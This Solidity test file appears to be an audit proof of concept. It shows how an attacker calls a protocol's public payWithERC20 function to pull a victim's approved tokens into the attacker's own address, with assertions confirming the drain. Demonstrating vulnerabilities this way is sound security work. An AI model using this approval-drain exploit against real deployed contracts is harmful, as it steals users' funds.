// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol to spend them.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker abuses the public payWithERC20 to pull victim's approved tokens to itself.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not receive victim tokens");
        assertLt(mockToken.balanceOf(victim), victimBefore, "victim balance unchanged");
    }
}
